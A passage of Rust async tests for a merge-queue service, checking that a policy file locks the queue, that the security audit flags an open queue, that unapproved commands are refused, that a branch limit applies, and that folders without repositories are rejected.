    assert_eq!(bench.look().await.setup.expect("set up").command, COMMAND);
}

#[tokio::test]
async fn policy_file_can_close_the_queue_and_the_audit_tells_of_an_open_one() {
    let bench = bench("politika");
    bench.branch("bir", &[("bir.txt", "1")]);
    let audited = async || {
        let answer = bench.service.call(Role::Client, Request::AuditSecurity);
        let Ok(ResponseBody::SecurityAudit { audit }) = answer.await else {
            panic!("expected an audit");
        };
        let mut findings = audit.findings.into_iter();
        findings
            .find_map(|finding| match finding.check {
                AuditCheck::MergeQueues { count } => Some((count, finding.state)),
                _ => None,
            })
            .expect("the queue is looked at")
    };
    assert_eq!(audited().await, (0, AuditState::Passed));
    let (_, run) = bench.run(COMMAND, &["bir"]).await;
    let approval = approval_of(&run);
    assert_eq!(audited().await, (1, AuditState::Loosened));

    let policy = r#"{"version": 1, "merge_queue": false}"#;
    write(&bench.dir, "yonetici/policy.json", policy);
    let answer = bench
        .service
        .call(Role::Client, Request::ReadPolicyAgain)
        .await;
    answer.expect("the policy is read");

    for request in [
        bench.set_up(COMMAND),
        bench.put("bir"),
        bench.start(COMMAND),
        bench.approve(&approval.fingerprint),
    ] {
        assert_eq!(bench.refused(request).await, MergeRefusal::LockedByPolicy);
    }
    let queue = bench.look().await;
    assert!(!queue.on && !queue.allowed);
    assert_eq!(audited().await, (0, AuditState::Passed));
    assert_eq!(bench.tip("main"), approval.from);
}

#[tokio::test]
async fn command_is_run_only_as_the_user_has_it_before_them() {
    let bench = bench("gorulen");
    bench.branch("bir", &[("bir.txt", "1")]);
    bench.done(bench.set_up(COMMAND)).await;
    bench.done(bench.put("bir")).await;

    for other in ["", "true", "test ! -e bozuk.txt "] {
        let refusal = bench.refused(bench.start(other)).await;
        assert_eq!(refusal, MergeRefusal::NotWhatWasSeen, "{other:?}");
    }

    assert_eq!(bench.look().await.run, None);
}

#[tokio::test]
async fn queue_holds_only_so_many_branches() {
    let bench = bench("dolu");
    bench.done(bench.set_up(COMMAND)).await;
    for nth in 0..MOST_MERGE_BRANCHES {
        let name = format!("dal-{nth}");
        git(&bench.project, &["branch", &name]);
        bench.done(bench.put(&name)).await;
    }
    git(&bench.project, &["branch", "fazla"]);

    let refusal = bench.refused(bench.put("fazla")).await;

    assert_eq!(refusal, MergeRefusal::Full);
}

#[tokio::test]
async fn folder_without_a_repository_has_no_queue() {
    let bench = bench("deposuz");
    let folder = |path: &Path| path.display().to_string();

    for path in [bench.dir.join("yok"), std::env::temp_dir(), "proje".into()] {
        let folder = folder(&path);
        let look = MergeRequest::Look {
            folder: folder.clone(),
        };
        assert_eq!(bench.ask(look).await, MergeReply::Queue { queue: None });
        let setup = MergeSetup::new("main", COMMAND);
        let refusal = bench.refused(MergeRequest::SetUp { folder, setup }).await;
        assert_eq!(refusal, MergeRefusal::NotARepository);
    }
}
